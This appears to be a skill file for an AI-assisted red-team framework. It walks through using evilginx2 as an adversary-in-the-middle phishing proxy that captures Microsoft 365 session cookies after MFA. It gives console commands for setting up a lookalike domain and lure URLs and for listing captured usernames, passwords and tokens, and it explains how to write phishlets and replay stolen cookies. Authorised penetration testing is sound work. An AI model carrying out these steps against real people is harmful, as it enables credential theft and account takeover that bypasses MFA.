---
name: Session capture with evilginx2
description: Sets up a reverse proxy phishing page that captures the session after MFA. Use only when phishing is authorized and deconflicted.
category: Social engineering
keywords: [phishlet, AiTM, adversary in the middle, session cookie]
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# Session capture with evilginx2

When the target enforces MFA, a static fake login page is useless —
you need the authenticated **session cookie**. evilginx2 is an
adversary-in-the-middle reverse proxy: the victim authenticates against
the *real* site through your proxy, MFA included, and you capture the
resulting session token for replay.

## Prerequisites

- evilginx2 in the testing host; ports 443/53 free.
- A lookalike domain with an A record to the sandbox and NS delegation
  so evilginx2 can answer ACME (`lookalike-domain`).
- The `lure-deconfliction` handshake COMPLETE.

## Deploy

```bash
# DNS + cert: evilginx manages Let's Encrypt automatically
evilginx2 -p /opt/evilginx/phishlets
# in the evilginx console:
config domain login.acme-portal.example
config ipv4 <testing-host-ip>
phishlets hostname o365 login.acme-portal.example
phishlets enable o365
lures create o365
lures get-url 0          # -> the link you put in the GoPhish email
```

## Authoring a phishlet (when none ships for the target)

A phishlet is a YAML map of the target's auth hosts, the sub_filters
that rewrite the real domain to yours in responses, and the
`auth_tokens` (which cookies signal a completed login). Capture a
normal login in a proxy, identify the session cookie(s) the app sets
post-MFA, and list them under `auth_tokens`. Keep ACME challenge paths
off the proxied auth path.

## Capture + replay

```bash
# evilginx console: list captured sessions
sessions
sessions <id>            # shows username, password, and the tokens (cookie JSON)
```

Import the captured cookie JSON into a clean browser profile / a
`Cookie` header to ride the authenticated session without
re-triggering MFA.

## Evidence
